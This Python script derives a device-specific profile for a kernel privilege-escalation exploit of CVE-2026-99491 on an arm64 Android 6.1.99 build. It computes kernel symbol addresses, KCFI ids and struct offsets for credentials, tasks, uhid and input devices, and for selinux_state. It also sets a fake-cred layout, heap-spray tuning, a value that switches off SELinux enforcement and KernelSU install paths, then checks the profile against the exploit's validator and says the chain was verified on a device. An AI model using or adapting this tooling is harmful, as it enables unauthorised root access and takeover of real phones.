#!/usr/bin/env python3
"""从 raw Image + BTF + kallsyms_parsed.txt 派生 6.1.99 profile。

不依赖 ELF，不调用 adapt.py。输出 profile JSON + 字段来源表 + 自检结果。
"""
import argparse
import importlib.util
import json
import struct
import sys

ap = argparse.ArgumentParser(description=__doc__)
ap.add_argument('--kallsyms', required=True,
                help='kallsyms_parsed.txt（vmlinux-to-elf 输出）')
ap.add_argument('--image', required=True,
                help='裸 Image（文件偏移 = 符号地址 - _text）')
ap.add_argument('--btf-py', required=True,
                help='btf.py BTF 解析器（同 tools/btf_check.py 所用）')
ap.add_argument('--out-json', default='profile_6.1.99.json')
ap.add_argument('--out-src', default='profile_6.1.99.sources.md')
A = ap.parse_args()

KALLSYMS = A.kallsyms
IMAGE = A.image
BTF_PY = A.btf_py
OUT_JSON = A.out_json
OUT_SRC = A.out_src

# ---------------------------------------------------------------- kallsyms
syms = {}
with open(KALLSYMS, 'r', encoding='utf-8', errors='replace') as f:
    for line in f:
        p = line.split()
        if len(p) == 3:
            syms[p[2]] = int(p[0], 16)

TEXT = syms['_text']
img = open(IMAGE, 'rb').read()


def img_u32(va):
    return struct.unpack_from('<I', img, va - TEXT)[0]


def kcfi_of(name):
    return img_u32(syms[name] - 4)


# ---------------------------------------------------------------- BTF
sys.argv = ['btf']
spec = importlib.util.spec_from_file_location('btf', BTF_PY)
btf = importlib.util.module_from_spec(spec)
spec.loader.exec_module(btf)
types = btf.types


def find_struct(name):
    for i, t in enumerate(types):
        if t and t['kind'] in (4, 5) and t['name'] == name:
            return i, t
    raise KeyError(name)


def member(t, name):
    for m in t['members']:
        if m['name'] == name:
            return m
    raise KeyError('%s.%s' % (t['name'], name))


def off(t, name):
    return member(t, name)['bitoff'] // 8


def size_of(tid):
    t = types[tid]
    while t['kind'] in (8, 9, 10, 11, 18):  # ptr/const/volatile/restrict/typedef
        t = types[t['size']]
    return t['size']


def path_off(t, *names):
    cur = t
    total = 0
    for n in names:
        m = member(cur, n)
        total += m['bitoff'] // 8
        cur = types[m['type']]
        while cur['kind'] in (8, 9, 10, 11, 18):
            cur = types[cur['size']]
    return total


_, cred = find_struct('cred')
_, task = find_struct('task_struct')
_, rq = find_struct('rq')
_, idev = find_struct('input_dev')
_, ihandle = find_struct('input_handle')
_, ihandler = find_struct('input_handler')
_, uhid = find_struct('uhid_device')
_, sel = find_struct('selinux_state')
_, wq = find_struct('wait_queue_head')
_, work = find_struct('work_struct')
_, absinfo = find_struct('input_absinfo')

# cred 的匿名 union（rcu）
rcu_union = None
for m in cred['members']:
    if m['name'] == '' and m['bitoff'] // 8 == 0xa0:
        rcu_union = types[m['type']]
        break
assert rcu_union is not None
cred_rcu_off = 0xa0 + off(rcu_union, 'rcu')
cred_rcu_size = size_of(member(rcu_union, 'rcu')['type'])

# uhid_event.u.input2.data（path_off 已含 input_buf 自身偏移）
uhid_data_off = path_off(uhid, 'input_buf', 'u', 'input2', 'data')
uhid_waitq_off = off(uhid, 'waitq')
uhid_waitq_self = uhid_waitq_off + off(wq, 'head')
uhid_worker_off = off(uhid, 'worker')
uhid_worker_func_off = uhid_worker_off + off(work, 'func')

# ---------------------------------------------------------------- 反汇编常量
# prepare_creds 内第一条 bl 到 kmem_cache_alloc
pc = syms['prepare_creds']
cred_site = None
for i in range(0, 96):
    insn = img_u32(pc + i * 4)
    if (insn & 0xfc000000) == 0x94000000:  # bl
        imm = insn & 0x03ffffff
        if imm & (1 << 25):
            imm -= (1 << 26)
        tgt = pc + i * 4 + imm * 4
        if tgt == syms['kmem_cache_alloc']:
            cred_site = pc + i * 4
            break
assert cred_site is not None, 'prepare_creds: bl kmem_cache_alloc not found'

cap_last_cap = img_u32(syms['cap_last_cap'])

# ---------------------------------------------------------------- profile
prof = {
    'format': 1,
    'cve': 'CVE-2026-99491',
    'release': '6.1.99-android14-11-g5859fbdbad8c',
    'arch': 'arm64',
    'label': 'AMP-AN00 6.1.99-android14-11 (static-derived, device-verified 2026-11-29)',
    'verified': 1,
    'page_size': 4096,

    'sym_uhid_worker': syms['uhid_device_add_worker'],
    # 6.1.99 无 input_handle_events_default；该键只被写入 input_handle+40
    # （d_node.next），grab 路径不遍历 d_node，故占位无害。
    'sym_ihe_default': syms['input_inject_event'],
    'sym_inject_event': syms['input_inject_event'],
    'sym_selinux_state': syms['selinux_state'],
    'sym_init_cred': syms['init_cred'],
    'sym_per_cpu_offset': syms['__per_cpu_offset'],
    'sym_runqueues': syms['runqueues'],
    'sym_input_dev_list': syms['input_dev_list'],
    'sym_sig_enforce': syms['sig_enforce'],


    'cred_site_low21': cred_site & 0x1fffff,
    # 6.1.99 无 handle_events 字段，该 KCFI id 不被使用。
    'kcfi_handle_events': 0,
    'kcfi_handler_event': kcfi_of('input_inject_event'),

    # 假对象布局：h/p/d 相邻，d 从 768 起（640+128），1608 字节到 2375，
    # 不与 e(2400)/scratch(2560)/fake(3002) 重叠。
    'c_off_h': 512,
    'c_off_p': 640,
    'c_off_d': 768,
    'c_off_e': 2400,
    'c_off_scratch': 2560,
    'c_off_fake': 3002,   # (0x56 + 3002) % 8 == 0: the fake cred must be 8-byte aligned

    'ts_off_cred': off(task, 'cred'),
    'ts_off_real_cred': off(task, 'real_cred'),
    'ts_off_comm': off(task, 'comm'),
    'rq_off_curr': off(rq, 'curr'),
    'rq_off_idle': off(rq, 'idle'),

    'uhid_input_buf_data_off': uhid_data_off,
    'uhid_waitq_head_off': off(uhid, 'head'),
    'uhid_outq_off': off(uhid, 'outq'),
    'uhid_worker_off': uhid_worker_off,
    'uhid_worker_func_off': uhid_worker_func_off,
    # raw_data = uhid+data_off；hid_field_extract(raw_data+1, offset=8+j*32)
    # => 读地址 = uhid + data_off + 2 + 4*j
    'uhid_serial_read_base_off': uhid_data_off + 2,
    'uhid_waitq_self': uhid_waitq_self,

    'input_dev_size': idev['size'],
    'input_dev_evbit_off': off(idev, 'evbit'),
    'input_dev_swbit_off': off(idev, 'swbit'),
    'input_dev_grab_off': off(idev, 'grab'),
    'input_dev_event_lock_off': off(idev, 'event_lock'),
    'input_dev_num_vals_off': off(idev, 'num_vals'),
    'input_dev_max_vals_off': off(idev, 'max_vals'),
    'input_dev_vals_off': off(idev, 'vals'),
    'input_dev_absbit_off': off(idev, 'absbit'),
    'input_dev_absinfo_off': off(idev, 'absinfo'),
    'input_dev_event_off': off(idev, 'event'),
    'input_dev_hlist_off': off(idev, 'h_list'),
    'input_dev_inhibited_off': off(idev, 'inhibited'),
    'input_dev_id_off': off(idev, 'id'),
    'input_dev_node_off': off(idev, 'node'),
    'absinfo_size': absinfo['size'],
    'input_handle_size': ihandle['size'],
    'input_handle_dev_off': off(ihandle, 'dev'),
    'input_handle_handler_off': off(ihandle, 'handler'),
    # 6.1.99 无 handle_events；40 落在 d_node.next，grab 路径不使用。
    'input_handle_events_off': 40,
    'input_handler_event_off': off(ihandler, 'event'),

    'cred_req': cred['size'],
    'cred_bytes': cred['size'],
    'cred_uid_off': off(cred, 'uid'),
    'cred_euid_off': off(cred, 'euid'),
    'cred_securebits_off': off(cred, 'securebits'),
    'cred_cap_permitted_off': off(cred, 'cap_permitted'),
    'cred_cap_effective_off': off(cred, 'cap_effective'),
    'cred_cap_bset_off': off(cred, 'cap_bset'),
    'cred_security_off': off(cred, 'security'),
    'cred_user_off': off(cred, 'user'),
    'cred_user_ns_off': off(cred, 'user_ns'),
    'cred_rcu_off': cred_rcu_off,
    'cred_rcu_size': cred_rcu_size,

    'selinux_enforcing_off': off(sel, 'enforcing'),
    'selinux_initialized_off': off(sel, 'initialized'),
    # 4 字节写：enforcing=0, checkreqprot=0, initialized=1
    'selinux_restore_value': 1 << (8 * off(sel, 'initialized')),
    'selinux_shell_domain': 'u:r:shell:s0',

    'cap_last_cap': cap_last_cap,
    'cap_full_mask': (1 << (cap_last_cap + 1)) - 1,

    'spray_pairs': 24,
    'spray_len': 1664,
    'spray_count': 4096,
    'spray_spread_ms': 300,
    'spray_burst_min': 512,
    'spray_burst_step': 64,
    'spray_wait_ms': 0,
    'spray_hold_wait_ms': 10000,
    'spray_fill': 64,
    'spray_trigger_rounds': 4,
    'spray_respray_rounds': 3,
    'spray_cpu': 0,
    'spray_skb_req': 2048,

    'pm_binder_lib': 'libbinder_ndk.so',
    'pm_service': 'package',
    'pm_interface': 'android.content.pm.IPackageManager',
    'pm_txn_get_application_info': 9,
    'pm_txn_get_package_info': 3,
    'pm_user_id': 0,

    'ksu_manager': 'me.weishu.kernelsu',
    'ksu_manager_apk_root': '/data/app',
    'ksu_workdir': '/data/local/tmp/cve99491',
    'ksu_module_name': 'kernelsu.ko',
    'ksu_ksud_name': 'ksud',
    'ksu_ksud_path': '/data/adb/ksud',
    'ksu_ksu_bin_dir': '/data/adb/ksu/bin',
    'ksu_modules_dir': '/data/adb/modules',
    'ksu_lib_subpath': 'lib/arm64/libksud.so',
    'ksu_lib_subpath_v8a': 'lib/arm64-v8a/libksud.so',
}

# 地址以 hex 字符串输出（parser 两种都接受）
for k in list(prof):
    if k.startswith('sym_'):
        prof[k] = '0x%016x' % prof[k]

with open(OUT_JSON, 'w', encoding='utf-8') as f:
    json.dump(prof, f, indent=2)
    f.write('\n')

# ---------------------------------------------------------------- 自检
# 复刻 exp.c profile_validate()（exp.c:662-798）+ profile_check_runtime()
PJ_NUMS = [
    'format', 'verified', 'page_size',
    'sym_uhid_worker', 'sym_ihe_default', 'sym_inject_event',
    'sym_selinux_state', 'sym_init_cred', 'sym_per_cpu_offset',
    'sym_runqueues', 'sym_input_dev_list',
    'cred_site_low21', 'kcfi_handle_events', 'kcfi_handler_event',
    'c_off_h', 'c_off_p', 'c_off_d', 'c_off_e', 'c_off_scratch', 'c_off_fake',
    'ts_off_cred', 'ts_off_real_cred', 'ts_off_comm',
    'rq_off_curr', 'rq_off_idle',
    'uhid_input_buf_data_off', 'uhid_waitq_head_off', 'uhid_outq_off',
    'uhid_worker_off', 'uhid_worker_func_off', 'uhid_serial_read_base_off',
    'uhid_waitq_self',
    'input_dev_size', 'input_dev_evbit_off', 'input_dev_swbit_off',
    'input_dev_grab_off', 'input_dev_event_lock_off',
    'input_dev_num_vals_off', 'input_dev_max_vals_off', 'input_dev_vals_off',
    'input_dev_absbit_off', 'input_dev_absinfo_off', 'input_dev_event_off',
    'input_dev_hlist_off', 'input_dev_inhibited_off', 'input_dev_id_off',
    'input_dev_node_off', 'absinfo_size', 'input_handle_size',
    'input_handle_dev_off', 'input_handle_handler_off',
    'input_handle_events_off', 'input_handler_event_off',
    'cred_req', 'cred_bytes', 'cred_uid_off', 'cred_euid_off',
    'cred_securebits_off', 'cred_cap_permitted_off', 'cred_cap_effective_off',
    'cred_cap_bset_off', 'cred_security_off', 'cred_user_off',
    'cred_user_ns_off', 'cred_rcu_off', 'cred_rcu_size',
    'selinux_enforcing_off', 'selinux_initialized_off',
    'selinux_restore_value', 'cap_last_cap', 'cap_full_mask',
    'spray_pairs', 'spray_len', 'spray_count', 'spray_spread_ms',
    'spray_burst_min', 'spray_burst_step', 'spray_wait_ms',
    'spray_hold_wait_ms', 'spray_fill', 'spray_trigger_rounds',
    'spray_respray_rounds', 'spray_cpu', 'spray_skb_req',
    'pm_txn_get_application_info', 'pm_txn_get_package_info', 'pm_user_id',
]
PJ_STRS = [
    'cve', 'release', 'arch', 'label', 'pm_binder_lib', 'pm_service',
    'pm_interface', 'selinux_shell_domain', 'ksu_manager',
    'ksu_manager_apk_root', 'ksu_workdir', 'ksu_module_name', 'ksu_ksud_name',
    'ksu_ksud_path', 'ksu_ksu_bin_dir', 'ksu_modules_dir', 'ksu_lib_subpath',
    'ksu_lib_subpath_v8a',
]

checks = []


def chk(name, cond, detail=''):
    checks.append((name, bool(cond), detail))


def num(k):
    v = prof[k]
    return int(v, 0) if isinstance(v, str) else v


for k in PJ_NUMS:
    chk('key present: ' + k, k in prof and num(k) != 0xffffffff, repr(prof.get(k)))
for k in PJ_STRS:
    chk('string present: ' + k, bool(prof.get(k)), repr(prof.get(k)))

# 复刻 pj_apply_num 的宽度检查（4 字节字段不得溢出）
WIDTH4 = set(PJ_NUMS) - {
    'sym_uhid_worker', 'sym_ihe_default', 'sym_inject_event',
    'sym_selinux_state', 'sym_init_cred', 'sym_per_cpu_offset',
    'sym_runqueues', 'sym_input_dev_list', 'cred_site_low21',
    'kcfi_handle_events', 'kcfi_handler_event', 'cap_full_mask',
}
for k in PJ_NUMS:
    v = num(k)
    if k in WIDTH4:
        chk('%s fits u32' % k, 0 <= v <= 0xffffffff, hex(v))
    else:
        chk('%s fits u64' % k, 0 <= v <= 0xffffffffffffffff, hex(v))

# 复刻 pj_strs 的容量检查（strlen+1 <= cap）
STR_CAP = {
    'cve': 32, 'release': 128, 'arch': 32, 'label': 96,
    'pm_binder_lib': 64, 'pm_service': 64, 'pm_interface': 128,
    'selinux_shell_domain': 64, 'ksu_manager': 96,
    'ksu_manager_apk_root': 96, 'ksu_workdir': 192, 'ksu_module_name': 64,
    'ksu_ksud_name': 64, 'ksu_ksud_path': 192, 'ksu_ksu_bin_dir': 192,
    'ksu_modules_dir': 192, 'ksu_lib_subpath': 96,
    'ksu_lib_subpath_v8a': 96,
}
for k, cap in STR_CAP.items():
    chk('%s fits %d bytes' % (k, cap), len(prof[k]) + 1 <= cap,
        '%d+1<=%d' % (len(prof[k]), cap))

chk('format == 1', num('format') == 1)
chk('arch arm64/aarch64', prof['arch'] in ('arm64', 'aarch64'))
chk('cap_last_cap 1..62', 1 <= num('cap_last_cap') <= 62)
chk('cap_full_mask consistent',
    num('cap_full_mask') == (1 << (num('cap_last_cap') + 1)) - 1,
    hex(num('cap_full_mask')))

chk('cred_bytes 1..256', 1 <= num('cred_bytes') <= 256)
chk('cred_rcu fits', num('cred_rcu_off') + num('cred_rcu_size') <= num('cred_bytes'))
chk('cred_security fits', num('cred_security_off') + 8 <= num('cred_bytes'))
chk('cred_uid fits', num('cred_uid_off') + 4 <= num('cred_bytes'))
chk('cred_euid fits', num('cred_euid_off') + 4 <= num('cred_bytes'))
chk('cred_cap_effective fits',
    num('cred_cap_effective_off') + 8 <= num('cred_bytes'))

chk('input_dev_size != 0', num('input_dev_size') != 0)
chk('c_off_d + input_dev_size <= 4096',
    num('c_off_d') + num('input_dev_size') <= 4096,
    '%d+%d=%d' % (num('c_off_d'), num('input_dev_size'),
                  num('c_off_d') + num('input_dev_size')))
chk('c_off_e + 16 <= 4096', num('c_off_e') + 16 <= 4096)
chk('c_off_fake + cred_bytes <= 4096',
    num('c_off_fake') + num('cred_bytes') <= 4096)

chk('input_handle_size != 0', num('input_handle_size') != 0)
chk('handle events fits',
    num('input_handle_events_off') + 8 <= num('input_handle_size'))
chk('handle dev fits', num('input_handle_dev_off') + 8 <= num('input_handle_size'))
chk('handle handler fits',
    num('input_handle_handler_off') + 8 <= num('input_handle_size'))

DEV_OFFS = [
    ('input_dev_evbit_off', 8), ('input_dev_swbit_off', 8),
    ('input_dev_grab_off', 8), ('input_dev_event_lock_off', 4),
    ('input_dev_num_vals_off', 4), ('input_dev_max_vals_off', 4),
    ('input_dev_vals_off', 8), ('input_dev_absbit_off', 8),
    ('input_dev_absinfo_off', 8), ('input_dev_event_off', 8),
    ('input_dev_hlist_off', 16), ('input_dev_inhibited_off', 1),
]
for k, w in DEV_OFFS:
    chk('%s+%d <= input_dev_size' % (k, w),
        num(k) + w <= num('input_dev_size'),
        '%d+%d<=%d' % (num(k), w, num('input_dev_size')))

chk('selinux_initialized_off >= enforcing_off',
    num('selinux_initialized_off') >= num('selinux_enforcing_off'))
chk('selinux_initialized_off < 4', num('selinux_initialized_off') < 4)
chk('selinux_restore_value sets initialized bit',
    num('selinux_restore_value') == 1 << (8 * num('selinux_initialized_off')),
    hex(num('selinux_restore_value')))

dom = prof['selinux_shell_domain']
chk('selinux_shell_domain format',
    len(dom) >= 8 and dom.startswith('u:r:') and dom.endswith(':s0'), dom)

chk('spray_pairs 1..64', 1 <= num('spray_pairs') <= 64)
chk('spray_len >= input_dev_size',
    num('spray_len') >= num('input_dev_size'),
    '%d>=%d' % (num('spray_len'), num('input_dev_size')))
chk('spray_burst_min 32..65536', 32 <= num('spray_burst_min') <= 65536)
chk('spray_burst_step 8..4096', 8 <= num('spray_burst_step') <= 4096)
chk('spray_wait_ms <= 5000', num('spray_wait_ms') <= 5000)
chk('spray_hold_wait_ms <= 10000', num('spray_hold_wait_ms') <= 10000)
chk('spray_fill <= 4096', num('spray_fill') <= 4096)
chk('spray_trigger_rounds 1..16', 1 <= num('spray_trigger_rounds') <= 16)
chk('spray_respray_rounds 1..64', 1 <= num('spray_respray_rounds') <= 64)
chk('spray_cpu <= 63', num('spray_cpu') <= 63)
chk('spray_skb_req in [spray_len,8192]',
    num('spray_skb_req') >= num('spray_len') and num('spray_skb_req') <= 8192)

chk('serial_read_base <= waitq_self',
    num('uhid_serial_read_base_off') <= num('uhid_waitq_self'))
chk('(waitq_self - serial_base) % 4 == 0',
    (num('uhid_waitq_self') - num('uhid_serial_read_base_off')) % 4 == 0)
chk('worker_func >= worker_off',
    num('uhid_worker_func_off') >= num('uhid_worker_off'))
chk('worker_func >= serial_base',
    num('uhid_worker_func_off') >= num('uhid_serial_read_base_off'))
chk('(worker_func - serial_base) % 4 == 0',
    (num('uhid_worker_func_off') - num('uhid_serial_read_base_off')) % 4 == 0)

# 单调性 / 不重叠（用户要求）
chk('c_off_h < c_off_p', num('c_off_h') < num('c_off_p'))
chk('c_off_p < c_off_d', num('c_off_p') < num('c_off_d'))
chk('c_off_d < c_off_e', num('c_off_d') < num('c_off_e'))
chk('c_off_e < c_off_scratch', num('c_off_e') < num('c_off_scratch'))
chk('c_off_scratch < c_off_fake', num('c_off_scratch') < num('c_off_fake'))
chk('h/p no overlap', num('c_off_h') + num('input_handle_size') <= num('c_off_p'))
chk('p/d no overlap', num('c_off_p') + 128 <= num('c_off_d'))
chk('d/e no overlap', num('c_off_d') + num('input_dev_size') <= num('c_off_e'))
chk('e/scratch no overlap', num('c_off_e') + 16 <= num('c_off_scratch'))
chk('scratch/fake no overlap', num('c_off_scratch') + 16 <= num('c_off_fake'))
chk('fake fits input_buf', num('c_off_fake') + num('cred_bytes') <= 4096)

# 结构内偏移单调
for label, keys in [
    ('cred', ['cred_uid_off', 'cred_euid_off', 'cred_securebits_off',
              'cred_cap_permitted_off', 'cred_cap_effective_off',
              'cred_cap_bset_off', 'cred_security_off', 'cred_user_off',
              'cred_user_ns_off', 'cred_rcu_off']),
    ('task', ['ts_off_real_cred', 'ts_off_cred', 'ts_off_comm']),
    ('rq', ['rq_off_curr', 'rq_off_idle']),
    ('uhid', ['uhid_input_buf_data_off', 'uhid_waitq_self',
              'uhid_waitq_head_off', 'uhid_outq_off', 'uhid_worker_off',
              'uhid_worker_func_off']),
    ('input_dev', ['input_dev_evbit_off', 'input_dev_absbit_off',
                   'input_dev_swbit_off', 'input_dev_absinfo_off',
                   'input_dev_event_off', 'input_dev_grab_off',
                   'input_dev_event_lock_off', 'input_dev_hlist_off',
                   'input_dev_node_off', 'input_dev_num_vals_off',
                   'input_dev_max_vals_off', 'input_dev_vals_off',
                   'input_dev_inhibited_off']),
    ('input_handle', ['input_handle_dev_off', 'input_handle_handler_off',
                      'input_handle_events_off']),
]:
    vals = [num(k) for k in keys]
    chk('%s offsets monotonic' % label, vals == sorted(vals), str(vals))

# KCFI 取函数入口前 4 字节
chk('kcfi_handler_event == u32(input_inject_event-4)',
    num('kcfi_handler_event') == kcfi_of('input_inject_event'),
    '0x%08x' % num('kcfi_handler_event'))
chk('kcfi_handler_event == 0xf756b983',
    num('kcfi_handler_event') == 0xf756b983)

# 符号地址必须在内核 VA 空间；落在 Image 文件之外的属于 .bss（合法）
img_end = TEXT + len(img)
for k in PJ_NUMS:
    if k.startswith('sym_'):
        va = num(k)
        chk('%s >= _text' % k, va >= TEXT, hex(va))
        if va >= img_end:
            print('  note: %s = %s 在 .bss（Image 文件外，仅作运行时地址）'
                  % (k, hex(va)))

failed = [c for c in checks if not c[1]]
print('checks: %d, failed: %d' % (len(checks), len(failed)))
for name, ok, detail in checks:
    if not ok:
        print('  FAIL %s  %s' % (name, detail))
print('profile ->', OUT_JSON)

# ---------------------------------------------------------------- 来源表
SRC = {
    'format': '常量 1（exp.c:692 要求）',
    'cve': '常量',
    'release': '设备 uname -r（运行时 strcmp，exp.c:870）',
    'arch': '设备 uname -m = aarch64',
    'label': '人工标注（2026-11-29 实机验证通过）',
    'verified': '1（2026-11-29 实机验证：exec.mark = EXEC-OK，见 docs/09）',
    'page_size': '设备 sysconf(_SC_PAGESIZE)',
    'sym_uhid_worker': 'kallsyms: uhid_device_add_worker',
    'sym_ihe_default': '占位 = input_inject_event（6.1.99 无 input_handle_events_default）',
    'sym_inject_event': 'kallsyms: input_inject_event',
    'sym_selinux_state': 'kallsyms: selinux_state',
    'sym_init_cred': 'kallsyms: init_cred',
    'sym_per_cpu_offset': 'kallsyms: __per_cpu_offset',
    'sym_runqueues': 'kallsyms: runqueues',
    'sym_input_dev_list': 'kallsyms: input_dev_list',
    'cred_site_low21': '反汇编: prepare_creds 内 bl kmem_cache_alloc 的地址 & 0x1fffff',
    'kcfi_handle_events': '占位 0（6.1.99 无 handle_events，未使用）',
    'kcfi_handler_event': '反汇编: u32(input_inject_event-4)',
    'c_off_h': '人工布局（input_buf 内）',
    'c_off_p': '人工布局',
    'c_off_d': '人工布局（= c_off_p + sizeof(input_handler)）',
    'c_off_e': '人工布局',
    'c_off_scratch': '人工布局',
    'c_off_fake': '人工布局；3002 使 (0x56+3002)%8==0，fake cred 8 字节对齐（3000 未对齐会 panic，见 docs/09 §3）',
    'ts_off_cred': 'BTF: task_struct.cred',
    'ts_off_real_cred': 'BTF: task_struct.real_cred',
    'ts_off_comm': 'BTF: task_struct.comm',
    'rq_off_curr': 'BTF: rq.curr',
    'rq_off_idle': 'BTF: rq.idle',
    'uhid_input_buf_data_off': 'BTF: uhid_device.input_buf + uhid_event.u.input2.data',
    'uhid_waitq_head_off': 'BTF: uhid_device.head',
    'uhid_outq_off': 'BTF: uhid_device.outq',
    'uhid_worker_off': 'BTF: uhid_device.worker',
    'uhid_worker_func_off': 'BTF: uhid_device.worker + work_struct.func',
    'uhid_serial_read_base_off': 'BTF data_off + 2（hid_field_extract(raw_data+1, offset=8)）',
    'uhid_waitq_self': 'BTF: uhid_device.waitq + wait_queue_head.head',
    'input_dev_size': 'BTF: sizeof(input_dev)',
    'input_dev_evbit_off': 'BTF: input_dev.evbit',
    'input_dev_swbit_off': 'BTF: input_dev.swbit',
    'input_dev_grab_off': 'BTF: input_dev.grab',
    'input_dev_event_lock_off': 'BTF: input_dev.event_lock',
    'input_dev_num_vals_off': 'BTF: input_dev.num_vals',
    'input_dev_max_vals_off': 'BTF: input_dev.max_vals',
    'input_dev_vals_off': 'BTF: input_dev.vals',
    'input_dev_absbit_off': 'BTF: input_dev.absbit',
    'input_dev_absinfo_off': 'BTF: input_dev.absinfo',
    'input_dev_event_off': 'BTF: input_dev.event',
    'input_dev_hlist_off': 'BTF: input_dev.h_list',
    'input_dev_inhibited_off': 'BTF: input_dev.inhibited',
    'input_dev_id_off': 'BTF: input_dev.id',
    'input_dev_node_off': 'BTF: input_dev.node',
    'absinfo_size': 'BTF: sizeof(input_absinfo)',
    'input_handle_size': 'BTF: sizeof(input_handle)',
    'input_handle_dev_off': 'BTF: input_handle.dev',
    'input_handle_handler_off': 'BTF: input_handle.handler',
    'input_handle_events_off': '占位 40（= d_node.next；grab 路径不遍历 d_node）',
    'input_handler_event_off': 'BTF: input_handler.event',
    'cred_req': 'BTF: sizeof(cred)（cred_jar object_size）',
    'cred_bytes': 'BTF: sizeof(cred)',
    'cred_uid_off': 'BTF: cred.uid',
    'cred_euid_off': 'BTF: cred.euid',
    'cred_securebits_off': 'BTF: cred.securebits',
    'cred_cap_permitted_off': 'BTF: cred.cap_permitted',
    'cred_cap_effective_off': 'BTF: cred.cap_effective',
    'cred_cap_bset_off': 'BTF: cred.cap_bset',
    'cred_security_off': 'BTF: cred.security',
    'cred_user_off': 'BTF: cred.user',
    'cred_user_ns_off': 'BTF: cred.user_ns',
    'cred_rcu_off': 'BTF: cred 匿名 union.rcu',
    'cred_rcu_size': 'BTF: sizeof(callback_head)',
    'selinux_enforcing_off': 'BTF: selinux_state.enforcing',
    'selinux_initialized_off': 'BTF: selinux_state.initialized',
    'selinux_restore_value': '反汇编/BTF: 1 << (8*initialized_off)（enforcing=0, initialized=1）',
    'selinux_shell_domain': '设备 ps -Z（shell 域）',
    'cap_last_cap': 'Image: cap_last_cap 变量值',
    'cap_full_mask': '(1 << (cap_last_cap+1)) - 1',
    'spray_pairs': '沿用 6.12 profile（几何参数，非内核派生）',
    'spray_len': '沿用 6.12 profile（>= input_dev_size）',
    'spray_count': '沿用 6.12 profile',
    'spray_spread_ms': '沿用 6.12 profile',
    'spray_burst_min': '沿用 6.12 profile（需 reclaim-probe 校准）',
    'spray_burst_step': '沿用 6.12 profile',
    'spray_wait_ms': '沿用 6.12 profile',
    'spray_hold_wait_ms': '沿用 6.12 profile',
    'spray_fill': '沿用 6.12 profile',
    'spray_trigger_rounds': '沿用 6.12 profile',
    'spray_respray_rounds': '沿用 6.12 profile',
    'spray_cpu': '沿用 6.12 profile',
    'spray_skb_req': '沿用 6.12 profile（ALIGN(spray_len,64)+ALIGN(skb_shared_info,64)）',
    'pm_binder_lib': 'Android 通用 ABI（沿用 6.12 profile）',
    'pm_service': 'Android 通用 ABI',
    'pm_interface': 'Android 通用 ABI',
    'pm_txn_get_application_info': 'Android 通用 ABI',
    'pm_txn_get_package_info': 'Android 通用 ABI',
    'pm_user_id': 'Android 通用 ABI',
    'ksu_manager': 'KernelSU 默认',
    'ksu_manager_apk_root': 'KernelSU 默认',
    'ksu_workdir': 'KernelSU 默认',
    'ksu_module_name': 'KernelSU 默认',
    'ksu_ksud_name': 'KernelSU 默认',
    'ksu_ksud_path': 'KernelSU 默认',
    'ksu_ksu_bin_dir': 'KernelSU 默认',
    'ksu_modules_dir': 'KernelSU 默认',
    'ksu_lib_subpath': 'KernelSU 默认',
    'ksu_lib_subpath_v8a': 'KernelSU 默认',
}

with open(OUT_SRC, 'w', encoding='utf-8') as f:
    f.write('| 字段 | 值 | 来源 |\n|---|---|---|\n')
    for k in prof:
        f.write('| `%s` | `%s` | %s |\n' % (k, prof[k], SRC.get(k, '?')))
print('sources ->', OUT_SRC)

sys.exit(1 if failed else 0)
